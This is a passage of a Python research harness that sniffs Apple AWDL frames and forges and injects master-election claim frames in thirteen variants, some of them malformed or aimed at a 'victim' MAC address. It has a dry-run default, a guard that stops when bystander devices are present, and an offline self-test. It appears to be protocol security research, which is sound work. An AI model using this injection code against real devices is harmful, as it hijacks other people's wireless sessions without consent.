    # variant adds to the same transcript rather than overwriting it.
    mode = "TRANSMIT" if ARGS.transmit else "DRY RUN"
    tee = Tee(os.path.join(ARGS.outdir, f"{tag}_run.txt"))
    sys.stdout = tee
    sys.stderr = tee
    print("\n" + "=" * 72)
    print(f"[*] {tag}  {mode}  {time.strftime('%Y-%m-%d %H:%M:%S')}  "
          f"epoch {time.time():.3f}")
    print(f"[*] command: {' '.join(sys.argv)}")
    print("=" * 72)

    print(f"[*] variant {tag}: {VARIANTS[tag]}")

    # If a saved template exists, every run uses that one frame. Without it each
    # variant sniffs its own template and the session compares different frames:
    # V0 built from a 354-byte sync frame off the Apple device against V2 built
    # from a 283-byte master frame off the handset is not a single-variable
    # comparison, and the difference gets blamed on the variant.
    reused = None
    if ARGS.template_file and os.path.exists(ARGS.template_file):
        with open(ARGS.template_file, "rb") as f:
            reused = f.read()
        ok, why = chain_ok(reused)
        if not ok:
            sys.exit(f"[!] the saved template at {ARGS.template_file} is not "
                     f"usable ({why}). Delete it and start again.")
        d = decode(reused)
        sm = (d or {}).get("self_metric")
        klass = ("Google's stack" if sm is not None and sm <= 2
                 else "Apple" if sm is not None else "unknown")
        print(f"[*] reusing the saved template: {len(reused)} bytes, "
              f"subtype {reused[OFF_SUBTYPE]}, from "
              f"{d['sender'] if d else 'unknown'} ({klass}, self metric {sm})")
        print("    blocks it carries: "
              + ", ".join(str(t) for t, _, _ in tlv_walk(reused)[0]))

    print(f"[*] sniffing on {ARGS.iface}")
    sniffer = AsyncSniffer(iface=ARGS.iface, prn=on_frame, store=0)
    sniffer.start()

    deadline = time.time() + LISTEN_S
    while time.time() < deadline:
        time.sleep(1)
        with state["lock"]:
            tmpl, inc = state["template"], state["incumbent"]
        print(f"    frames={stats['frames']} awdl={stats['awdl']} "
              f"election={stats['election_frames']} senders={len(senders)}"
              + (f"  incumbent={inc['master']} ctr={inc['counter']} "
                 f"met={inc['metric']}" if inc else ""))
        # Keep listening for a Master Indication Frame rather than settling for
        # the first Periodic Sync Frame that arrives. The whole window is only
        # LISTEN_S seconds, so waiting it out costs nothing.
        if tmpl is not None and tmpl[OFF_SUBTYPE] == 3 and inc:
            break

    with state["lock"]:
        template, inc = state["template"], state["incumbent"]
    if reused is not None:
        template = reused                 # the saved frame always wins
    if template is None:
        sniffer.stop()
        sys.exit(no_template_reason())
    if reused is None and ARGS.template_file:
        # first run of the session: save it so the other eleven reuse it
        os.makedirs(os.path.dirname(ARGS.template_file) or ".", exist_ok=True)
        with open(ARGS.template_file, "wb") as f:
            f.write(template)
        print(f"[*] template saved to {ARGS.template_file}; every later run "
              f"in this session will reuse this exact frame")
    if template[OFF_SUBTYPE] != 3:
        print(f"\n[!] WARNING: no Master Indication Frame was heard in "
              f"{LISTEN_S} s, so the template is subtype "
              f"{template[OFF_SUBTYPE]}, a Periodic Sync Frame, from "
              f"{decode(template)['sender']}. It carries the election block, "
              f"so the run will proceed, but a sync frame is a weaker vehicle "
              f"for a master claim than a Master Indication Frame. Write that "
              f"on the run sheet. If the iPad has gone quiet, re-open the "
              f"AirDrop sheet and run the variant again.")

    # Who else is in the room, and does that make it unsafe to transmit? The
    # rules are in classify_room; only the name cache is handled here.
    #
    # Only about one frame in five carries a device name, so in a thin listening
    # window the name may not have been heard yet. Names are therefore
    # remembered across the whole session in a small file, so a name learnt
    # during the radio check or in run 1 still applies in run 12.
    remembered = load_names()
    for s, nm in remembered.items():
        peer_names.setdefault(s, nm)
    save_names(peer_names)

    given = {m.strip().lower() for m in (ARGS.ours or "").split(",") if m.strip()}
    ours, strangers, faint, rows = classify_room(
        dict(senders), self_metrics, peer_names, signals,
        ours_addr=given, our_mac=ARGS.our_mac)

    print("\n[*] who is in the room")
    print(f"      {'address':19}{'frames':>7}{'own metric':>11}{'signal':>8}  "
          f"{'name':16}{'verdict':10} why")
    for r in rows:
        print(f"      {r['addr']:19}{r['frames']:7}"
              f"{('-' if r['metric'] is None else r['metric']):>11}"
              f"{('-' if r['dbm'] is None else str(r['dbm']) + 'dBm'):>8}  "
              f"{(r['name'] or '-'):16}{r['verdict']:10} {r['why']}")
    print(f"      ours {len([r for r in rows if r['verdict'] == 'ours'])}, "
          f"strangers close enough to be affected {len(strangers)}, "
          f"too faint to reach {len(faint)}")

    # The evidence behind the bystander decision goes on disk, not only on
    # screen, so a session can be audited afterwards rather than argued about.
    if ARGS.outdir:
        try:
            with open(os.path.join(ARGS.outdir, "room.json"), "w") as f:
                json.dump({"variant": tag, "rows": rows,
                           "strangers": sorted(strangers)}, f, indent=1)
        except OSError:
            pass

    if strangers and ARGS.transmit and not ARGS.allow_bystanders:
        sniffer.stop()
        print(f"\n[!] {len(strangers)} device(s) in the room are not ours "
              f"and are close enough to be affected: "
              + ", ".join(sorted(strangers)))
        print("    Transmitting would take over the group leadership of "
              "someone else's device, which we have no consent for. Move to a "
              "quieter time or place. --allow-bystanders overrides this, and "
              "should only be used if every address above has been identified "
              "in person.")
        sys.exit(EXIT_UNSAFE)

    # Never below zero. With --counter-delta -1 and no master audible the sum
    # is -1, which the frame packer cannot write at all and which would stop
    # the run. Zero is the honest floor: it is still a losing counter, which
    # is what V10 and V11 are asking for. Wrapping it round to the largest
    # possible value instead would make it win, which is the opposite.
    counter = max(0, (inc["counter"] if inc else 0) + ARGS.counter_delta)
    claim = build_claim(template, our_mac, counter, ARGS.metric)
    try:
        claim = apply_variant(claim, tag, ARGS.victim_mac, ARGS.other_mac)
    except NotApplicable as exc:
        # Not a failure. Nothing is wrong with the radio, the frame or the
        # phone. This variant simply cannot be built from the frame we copied,
        # and no retry will change that. Exit 3 so the driver skips it and
        # carries on with the others.
        print(f"\n[~] NOT APPLICABLE: {exc}")
        print("    Nothing is wrong. This message is being skipped and the "
              "rest of the session should continue.")
        if ARGS.outdir:
            try:
                with open(os.path.join(ARGS.outdir,
                                       f"{tag}_status.json"), "w") as f:
                    json.dump({"variant": tag, "status": "not_applicable",
                               "reason": str(exc)}, f, indent=1)
            except OSError:
                pass
        sniffer.stop()
        sys.exit(EXIT_NA)

    print(f"\n[*] frame to be sent, {len(claim)} bytes")
    d = decode(claim)
    if d:
        for k, v in d.items():
            print(f"      {k:14} = {v}")
    else:
        print("      (TLV 24 not findable in this frame, which is expected "
              "for V4 and is the point of that variant)")
    print("    TLV chain:")
    for t, ln, note in list_tlvs(claim):
        print(f"      type {t:3d} len {ln:5d} {note}")
    tail = tlv_trailer(claim)
    print(f"    after the last TLV: {len(tail)} bytes"
          + (f", 0x{tail.hex()}" if tail else "")
          + ("  (zero padding, normal)" if tail and not any(tail) else ""))

    # Self-check, so nobody has to eyeball the chain by hand. V4 is the one
    # variant whose whole purpose is a broken chain, so a failure there is the
    # expected result and anything else is the bug.
    ok, why = chain_ok(claim)
    if tag == "V4":
        if ok:
            print("\n[!] V4 SELF-CHECK FAILED: the chain still walks cleanly, "
                  "so the malformed block did not take effect. Do not "
                  "transmit. Note it in the run record.")
            sniffer.stop()
            sys.exit(1)
        print(f"\n[+] self-check OK: chain deliberately broken ({why}), which "
              f"is exactly what V4 is for.")
    else:
        if not ok:
            print(f"\n[!] SELF-CHECK FAILED: {why}. Do not transmit. Try "
                  f"--template-from <the iPad's MAC>, and if that does not "
                  f"fix it, note this in the run record.")
            sniffer.stop()
            sys.exit(1)
        print(f"\n[+] self-check OK: chain walks, TLV 5 and TLV 24 both present"
              + (", TLV 7 removed as intended" if tag == "V3" else ""))

    with open(os.path.join(ARGS.outdir, f"{tag}_frame.bin"), "wb") as f:
        f.write(claim)
    print(f"[*] exact frame written to {tag}_frame.bin")

    if not ARGS.transmit:
        sniffer.stop()
        print("\n[*] DRY RUN. Nothing transmitted. Check the TLV chain above, "
              "then rerun with --transmit.")
        return

    manifest = {
        "variant": tag, "description": VARIANTS[tag],
        "our_mac": ARGS.our_mac, "victim_mac": ARGS.victim_mac,
        "template_from": ARGS.template_from,
        "template_sender": decode(template)["sender"],
        "template_subtype": template[OFF_SUBTYPE],
        "fcs_stripped_from_capture": stats["fcs_stripped"],
        "incumbent": inc, "metric": ARGS.metric, "counter_start": counter,
        "rate_ms": ARGS.rate_ms, "duration_s": ARGS.duration,
        "frame_len": len(claim),
        "senders_before": dict(senders),
    }

    rt = struct.pack("<BBHI", 0, 0, 8, 0)
    t0 = time.time()
    manifest["start_epoch"] = t0
    print(f"\n[*] TRANSMITTING from epoch {t0:.3f}")
    seq = sent = 0
    try:
        while time.time() - t0 < ARGS.duration:
            f = advance(claim, seq, int((time.time() - t0) * 1_000_000))
            sendp(rt + f, iface=ARGS.iface, verbose=False)
            sent += 1
            seq = (seq + 1) & 0x0FFF
            counter += 1
            claim = build_claim(template, our_mac, counter, ARGS.metric)
            claim = apply_variant(claim, tag, ARGS.victim_mac, ARGS.other_mac)
            time.sleep(ARGS.rate_ms / 1000.0)
    except KeyboardInterrupt:
        pass
    t1 = time.time()
    sniffer.stop()
    manifest.update({"end_epoch": t1, "frames_sent": sent,
                     "senders_after": dict(senders),
                     "own_frames_seen_back": stats["own_frames_seen"]})
    with open(os.path.join(ARGS.outdir, f"{tag}_manifest.json"), "w") as f:
        json.dump(manifest, f, indent=2)
    print(f"[*] sent {sent} frames in {t1 - t0:.1f} s")
    print(f"[*] our own frames heard back on air: {stats['own_frames_seen']}")
    print(f"[*] manifest written to {tag}_manifest.json")
    print(f"\n[*] epochs for this run: START {t0:.3f}  END {t1:.3f}")
    print("    Write those two numbers on the run sheet.")


# ---------------------------------------------------------------------------
# --self-test
#
# No handset, no radio, no network, under two seconds. Every check below
# protects a property that a live session depends on, and every one of them
# would have caught a fault that cost a session. Each check names the thing it
# is protecting, and where a check exists because something went wrong on a
# particular day, the date is in its name.
#
# Run it with the scapy stub in 10_offline_harness/stubs on PYTHONPATH:
#   PYTHONPATH=../10_offline_harness/stubs python3 matrix.py --self-test
# Exit 0 means every check is green. What it cannot test is the hardware:
# injection, monitor mode and the devices themselves.
# ---------------------------------------------------------------------------

def _mkframe(tlvs, subtype=3, src="aa:bb:cc:dd:ee:ff"):
    """Build a synthetic but structurally exact AWDL action frame.

    tlvs     [(type, value_bytes)], laid down in the order given.
    subtype  the AWDL subtype byte, 3 for a master indication frame.
    src      802.11 addr2 as text.

    Returns bytes: a 24-byte 802.11 header with the AWDL BSSID in addr3, a
    16-byte AWDL fixed header, then the element chain. No radiotap and no FCS,
    which is what every parser in this file expects to be handed.
    """
    hdr = (b"\xd0\x00\x00\x00" + b"\xff" * 6
           + bytes.fromhex(src.replace(":", "")) + AWDL_BSSID + b"\x00\x00")
    awdl = bytes([0x7F]) + APPLE_OUI + bytes([0x08, 0x10, subtype]) + b"\x00" * 9
    body = b"".join(bytes([t]) + struct.pack("<H", len(v)) + v for t, v in tlvs)
    return hdr + awdl + body


def _t24(master="02:02:02:02:02:02", counter=100, distance=0, metric=600,
         self_metric=512):
    """A synthetic 40-byte element 24 value, written at the real offsets.

    Leader and crediting neighbour at 0 and 6, counter at 12, distance at 16,
    leader metric at 20, sender metric at 24. Offset 36, the sender counter, is
    left zero. Returns 40 bytes.
    """
    v = bytearray(40)
    v[0:6] = bytes.fromhex(master.replace(":", ""))
    v[6:12] = bytes.fromhex(master.replace(":", ""))
    struct.pack_into("<I", v, T24_MASTER_COUNTER, counter)
    struct.pack_into("<I", v, T24_DISTANCE, distance)
    struct.pack_into("<I", v, T24_MASTER_METRIC, metric)
    struct.pack_into("<I", v, T24_SELF_METRIC, self_metric)
    return bytes(v)


def _t5():
    """A synthetic 21-byte element 5 value, all zeros. build_claim fills it in."""
    return bytes(21)


def _dns_ptr(service, instance):
    """A synthetic element 2 value holding one DNS-SD PTR record.

    service   the service type's first label, e.g. "_companion-link".
    instance  the instance name the PTR points at.

    Returns the element value bytes, in the layout _dns_record parses: a u16
    size of name plus type byte, the name, the type byte 12 for PTR, a u16
    rdata size, two unused bytes, then the rdata.
    """
    def nm(*labels):
        return b"".join(bytes([len(x)]) + x.encode() for x in labels)
    name = nm(service, "_tcp") + b"\xc0\x0a"
    rdata = nm(instance) + b"\xc0\x00"
    body = name + bytes([12])
    return struct.pack("<H", len(body)) + body + struct.pack("<HH", len(rdata), 0) + rdata


def self_test():
    """Run every offline check and print one line per check.

    Takes no arguments and touches no hardware. Returns 0 when every check
    passes and 1 otherwise, so it can be handed straight to SystemExit. Covers
    the element-chain walker, frame decoding, the device-name reader, the
    bystander classifier, the thirteen variant builders including the two
    schedule copies V12 must move, the applicability rules, and the chain check
    applied to the frame about to be transmitted.
    """
    fails = []

    def check(name, cond, detail=None):
        print(("  PASS  " if cond else "  FAIL  ") + name
              + ("" if cond or detail is None else "   " + repr(detail)[:160]))
        if not cond:
            fails.append(name)

    print("\n1. the TLV walker")
    good = _mkframe([(4, bytes(73)), (5, _t5()), (24, _t24()), (7, bytes(9))])
    ents, end, note = tlv_walk(good)
    check("a clean chain walks to the end", note == "" and end == len(good))
    check("every block is found", [t for t, _, _ in ents] == [4, 5, 24, 7])
    padded = good + bytes(8)
    check("eight zero bytes are padding, not three blocks (9 Aug)",
          [t for t, _, _ in tlv_walk(padded)[0]] == [4, 5, 24, 7])
    fcs = good + b"\xe6\xb1\x45\xbb"
    check("a stale checksum read as payload is an overrun, not a block (9 Aug)",
          tlv_walk(fcs)[2] == "OVERRUNS")
    over = _mkframe([(4, bytes(10))])[:-5]
    check("a declared length past the end is OVERRUNS", tlv_walk(over)[2] == "OVERRUNS")
    check("find_tlv never returns an overrunning block", find_tlv(over, 4)[0] is None)
    check("a runt frame does not raise", tlv_walk(b"\x00" * 10)[0] == [])
    check("an empty frame does not raise", tlv_walk(b"")[0] == [])

    print("\n2. reading a frame")
    d = decode(good)
    check("the sender comes from addr2", d and d["sender"] == "aa:bb:cc:dd:ee:ff")
    check("the counter is read", d and d["counter"] == 100)
    check("the self metric is read", d and d["self_metric"] == 512)
    short = _mkframe([(5, _t5()), (24, _t24()[:24])])
    check("a truncated block 24 gives None, not a wrong number",
          (decode(short) or {}).get("self_metric") is None)

    print("\n3. the name reader (11 Aug: it invented names from port numbers)")
    ipad = _mkframe([(2, _dns_ptr("_applicationservicepairing", "iPad")),
                     (5, _t5()), (24, _t24())])
    check("an iPad is read correctly", peer_name(ipad) == "iPad")
    clink = _mkframe([(2, _dns_ptr("_companion-link", "CLink-887a7d831a6a")),
                      (5, _t5()), (24, _t24())])
    check("a stranger's name is read correctly",
          peer_name(clink) == "CLink-887a7d831a6a")
    def nm(*l):
        return b"".join(bytes([len(x)]) + x.encode() for x in l)
    srv_rd = struct.pack(">HHH", 0, 0, 7000) + nm("acc33ed6-b3b8-48b9-b430-2a1f7cd91b0e") + b"\xc0\x00"
    srv_body = nm("_airplay", "_tcp") + b"\xc0\x0a" + bytes([33])
    srv = struct.pack("<H", len(srv_body)) + srv_body + struct.pack("<HH", len(srv_rd), 0) + srv_rd
    airplay = _mkframe([(2, srv), (5, _t5()), (24, _t24())])
    check("the AirPlay record that stopped 11 August yields no name",
          peer_name(airplay) is None, peer_name(airplay))
    both = _mkframe([(2, srv), (2, _dns_ptr("_applicationservicepairing", "iPad")),
                     (5, _t5()), (24, _t24())])
    check("a name later in the frame is still found",
          peer_name(both) == "iPad", peer_name(both))
    pixel = _mkframe([(5, _t5()), (24, _t24(self_metric=1))])
    check("Android advertises no name, and None is the right answer",
          peer_name(pixel) is None)
    import random
    rnd = random.Random(20260811)
    invented = 0
    for _ in range(20000):
        body = bytes(rnd.randrange(256) for _ in range(rnd.randrange(4, 60)))
        if peer_name(_mkframe([(2, body), (5, _t5()), (24, _t24())])) is not None:
            invented += 1
    check("20,000 random blocks invent no names", invented == 0, invented)

    print("\n4. who is in the room (10 and 11 Aug: both directions went wrong)")
    C = classify_room
    ours, st, fa, rows = C({"a": 400, "b": 300, "c": 200, "d": 100},
                           {"a": 1, "b": 1, "c": 1, "d": 1}, {},
                           {k: [-20] for k in "abcd"})
    check("four rotated Google addresses fold to one device (10 Aug)",
          len(ours) == 4 and not st)
    ours, st, fa, _ = C({"pix": 400, "ipad": 300},
                        {"pix": 1, "ipad": 512}, {},
                        {"pix": [-20], "ipad": [-22]})
    check("our own iPad beside the aerial is ours, not a stranger (11 Aug)",
          "ipad" in ours and not st)
    ours, st, fa, _ = C({"pix": 400, "ipad": 300, "far": 90},
                        {"pix": 1, "ipad": 512, "far": 533}, {},
                        {"pix": [-20], "ipad": [-22], "far": [-78]},
                        ours_addr={"pix", "ipad"})
    check("a device 56 dB away cannot hear us and is not a stop (10 Aug)",
          "far" in fa and not st)
    ours, st, fa, _ = C({"pix": 400, "ipad": 300, "x": 300},
                        {"pix": 1, "ipad": 512, "x": 533}, {},
                        {"pix": [-20], "ipad": [-22], "x": [-24]},
                        ours_addr={"pix", "ipad"})
    check("a loud unidentified device IS a stranger", st == {"x"})
    ours2, st2, _, _ = C({"pix": 400, "ipad": 300, "x": 300},
                         {"pix": 1, "ipad": 512, "x": 533},
                         {"x": "iPad", "ipad": "iPad"},
                         {"pix": [-20], "ipad": [-22], "x": [-24]},
                         ours_addr={"pix", "ipad"})
    check("calling a stranger iPad changes nothing (11 Aug)",
          (ours2, st2) == (ours, st))
    ours3, st3, _, _ = C({"pix": 40, "ipad": 40, "x": 60},
                         {"pix": 1, "ipad": 512, "x": 533}, {},
                         {"pix": [-30], "ipad": [-32], "x": [-35]},
                         ours_addr={"pix", "ipad"})
    check("telling the guard the truth does not switch it off (11 Aug)",
          st3 == {"x"}, (ours3, st3))
    check("15 frames in one second is too few to stop a session (10 Aug)",
          not C({"pix": 4000, "z": 15}, {"pix": 1, "z": 65}, {},
                {"pix": [-20], "z": [-22]})[1])
    check("an empty room does not raise", C({}, {}, {}, {})[1] == set())
    check("every row carries the evidence for its verdict",
          all(r["why"] for r in rows))

    print("\n5. building the frames")
    tpl = _mkframe([(4, bytes(73)), (5, _t5()), (24, _t24()),
                    (7, bytes(9)), (33, bytes(10))])
    v0 = apply_variant(tpl, "V0", None)
    check("V0 changes nothing", v0 == tpl)
    check("V1 changes one byte, the version",
          sum(1 for a, b in zip(apply_variant(tpl, "V1", None), tpl) if a != b) == 1)
    check("V2 changes one byte, the type",
          sum(1 for a, b in zip(apply_variant(tpl, "V2", None), tpl) if a != b) == 1)
    v3 = apply_variant(tpl, "V3", None)
    check("V3 removes exactly block 7 and nothing else",
          len(tpl) - len(v3) == 12 and find_tlv(v3, 7)[0] is None
          and find_tlv(v3, 24)[0] is not None)
    v6 = apply_variant(tpl, "V6", None)
    check("V6 keeps the length exactly (this is the control the week needs)",
          len(v6) == len(tpl))
    check("V6 differs from V0 in exactly one byte",
          sum(1 for a, b in zip(v6, v0) if a != b) == 1)
    check("V6 leaves no block 7 to find", find_tlv(v6, 7)[0] is None)
    v7 = apply_variant(tpl, "V7", None)
    check("V7 removes block 33 and keeps block 7",
          find_tlv(v7, 33)[0] is None and find_tlv(v7, 7)[0] is not None)
    check("V4 breaks the chain, which is its whole point",
          tlv_walk(apply_variant(tpl, "V4", None))[2] == "OVERRUNS")
    for v in ("V0", "V1", "V2", "V3", "V6", "V7"):
        got = apply_variant(tpl, v, None)
        if v != "V4":
            check(f"{v} still carries both election blocks",
                  find_tlv(got, 24)[0] is not None and find_tlv(got, 5)[0] is not None)

    print("\n5b. the three new messages of 12 August")
    tpl18 = _mkframe([(4, bytes(73)), (5, _t5()), (24, _t24()),
                      (18, bytes([15, 3, 0, 3, 0xff, 0xff])
                       + b"\x2c\x80" * 8 + b"\x06\x51" + b"\x2c\x80" * 7),
                      (7, bytes(9)), (33, bytes(10))])
    import struct as _s
    # Through build_claim first, because that is what happens on the air and
    # it is build_claim that writes the metric into BOTH election records.
    # Testing apply_variant on a raw template skips that and asks a question
    # nobody ever poses.
    based = build_claim(tpl18, bytes.fromhex("020202020202"), 6000, 600)
    v0b = apply_variant(based, "V0", None)
    v10 = apply_variant(based, "V10", None)
    v11 = apply_variant(based, "V11", None)
    v12 = apply_variant(based, "V12", None)

    def mets(f):
        a, _ = find_tlv(f, 24)
        b, _ = find_tlv(f, 5)
        return (_s.unpack_from("<I", f, a + T24_MASTER_METRIC)[0],
                _s.unpack_from("<I", f, b + T5_MASTER_METRIC)[0])
    check("the distance is at offset 3 of block 5, measured on 11,085 frames",
          T5_DISTANCE == 3)
    check("V0 leaves the two election records AGREEING, which is what makes "
          "V10 and V11 a clean single-variable test",
          mets(v0b)[0] == mets(v0b)[1] == 600, mets(v0b))
    o5c, _ = find_tlv(v0b, 5)
    o24c, _ = find_tlv(v0b, 24)
    check("and the two records agree on the distance as well, which they did "
          "NOT before the offset was corrected on 12 August",
          v0b[o5c + T5_DISTANCE]
          == _s.unpack_from("<I", v0b, o24c + T24_DISTANCE)[0] == 0)
    check("V10 makes block 24 win and block 5 lose",
          mets(v10)[0] > mets(v10)[1], mets(v10))
    check("V11 makes block 5 win and block 24 lose",
          mets(v11)[1] > mets(v11)[0], mets(v11))
    check("V10 and V11 disagree in opposite directions",
          (mets(v10)[0] > mets(v10)[1]) and (mets(v11)[0] < mets(v11)[1]))
    for v, f in (("V10", v10), ("V11", v11), ("V12", v12)):
        check(f"{v} leaves the length unchanged", len(f) == len(v0b))
        check(f"{v} leaves the chain walking", tlv_walk(f)[2] == "")
    # The schedule appears TWICE and the first version of V12 rewrote one.
    # Build a frame with both copies, in the two different encodings a real
    # iPad uses, and require both to move.
    sched18 = bytes([15, 3, 0, 3, 0xff, 0xff]) + b"\x2c\x80" * 8 \
        + b"\x06\x51" + b"\x2c\x80" * 7
    sync = bytes(SYNC_CHANSEQ_OFF) + bytes([15, 1, 0, 3, 0xff, 0xff]) \
        + b"\x1d\x2e" * 8 + b"\x2b\x06" + b"\x1d\x2e" * 7 + b"\x00\x00"
    two = build_claim(_mkframe([(4, sync), (5, _t5()), (24, _t24()),
                                (18, sched18)]),
                      bytes.fromhex("020202020202"), 6000, 600)
    ARGS_CHANSEQ_TO[0] = 6
    v12b = apply_variant(two, "V12", None)

    def slots_at(f, at):
        n = f[at] + 1
        return [bytes(f[at + 6 + 2 * i:at + 8 + 2 * i]) for i in range(n)]
    a18 = find_tlv(v12b, 18)[0]
    a4 = find_tlv(v12b, 4)[0] + SYNC_CHANSEQ_OFF
    check("V12 moves every slot of block 18 to the target channel",
          set(slots_at(v12b, a18)) == {b"\x06\x51"}, slots_at(v12b, a18)[:3])
    check("V12 ALSO moves the copy inside block 4, which the first version "
          "left untouched, and in that copy's OWN different encoding",
          set(slots_at(v12b, a4)) == {b"\x2b\x06"}, slots_at(v12b, a4)[:3])
    check("V12 does not touch either block's length",
          find_tlv(v12b, 18)[1] == find_tlv(two, 18)[1]
          and find_tlv(v12b, 4)[1] == find_tlv(two, 4)[1])
    check("V12 leaves the frame the same length", len(v12b) == len(two))
    check("V12 leaves the chain walking", tlv_walk(v12b)[2] == "")
    ARGS_CHANSEQ_TO[0] = 149
    try:
        apply_variant(two, "V12", None)
        check("V12 refuses to invent a byte pattern for a channel the frame "
              "does not already use", False)
    except NotApplicable:
        check("V12 refuses to invent a byte pattern for a channel the frame "
              "does not already use", True)
    ARGS_CHANSEQ_TO[0] = 6
    nosched = _mkframe([(5, _t5()), (24, _t24())])
    try:
        apply_variant(nosched, "V12", None)
        check("V12 with no schedule at all is not applicable", False)
    except NotApplicable:
        check("V12 with no schedule at all is not applicable, not a failure",
              True)

    print("\n6. not applicable is not failure (11 Aug: it cost a session)")
    nov = _mkframe([(5, _t5()), (24, _t24()), (7, bytes(9))])   # no block 33
    for v, why in (("V7", "block 33"),):
        try:
            apply_variant(nov, v, None)
            check(f"{v} on a frame with no {why} says so", False)
        except NotApplicable:
            check(f"{v} on a frame with no {why} raises NotApplicable", True)
        except SystemExit:
            check(f"{v} on a frame with no {why} must NOT raise SystemExit", False)
    no7 = _mkframe([(5, _t5()), (24, _t24()), (33, bytes(10))])
    for v in ("V3", "V6"):
        try:
            apply_variant(no7, v, None)
            check(f"{v} on a frame with no block 7 says so", False)
        except NotApplicable:
            check(f"{v} on a frame with no block 7 raises NotApplicable", True)
    for v, arg in (("V5", "victim"), ("V9", "other")):
        try:
            apply_variant(tpl, v, None, None)
            check(f"{v} with no {arg} address says so", False)
        except NotApplicable:
            check(f"{v} with no {arg} address raises NotApplicable", True)
    check("NotApplicable is not a SystemExit, so a caller can tell them apart",
          not issubclass(NotApplicable, SystemExit))
    check("the four exit codes are all different",
          len({EXIT_OK, EXIT_FAILED, EXIT_UNSAFE, EXIT_NA}) == 4)
    for v in ("V0", "V1", "V2", "V4", "V8"):
        try:
            apply_variant(tpl, v, None, None)
            check(f"{v} is applicable to any frame", True)
        except NotApplicable as e:
            check(f"{v} is applicable to any frame", False, str(e))

    print("\n7. the chain we are about to transmit")
    ok, why = chain_ok(tpl)
    check("a good frame passes", ok, why)
    ok2, _ = chain_ok(tpl + b"\xe6\xb1\x45\xbb")
    check("a frame with a stale checksum on it does not", not ok2)
    ok3, _ = chain_ok(apply_variant(tpl, "V4", None))
    check("the deliberately broken one does not", not ok3)

    print("")
    if fails:
        print(f"SELF TEST FAILED: {len(fails)} check(s)")
        for f in fails:
            print("   " + f)
        return 1
    print("SELF TEST PASSED: every check above is green.")
    print("No phone and no radio were needed. What this cannot test is the")
    print("hardware: injection, monitor mode and the phones themselves.")
    return 0


if __name__ == "__main__":
    if "--self-test" in sys.argv:
        raise SystemExit(self_test())
    main()
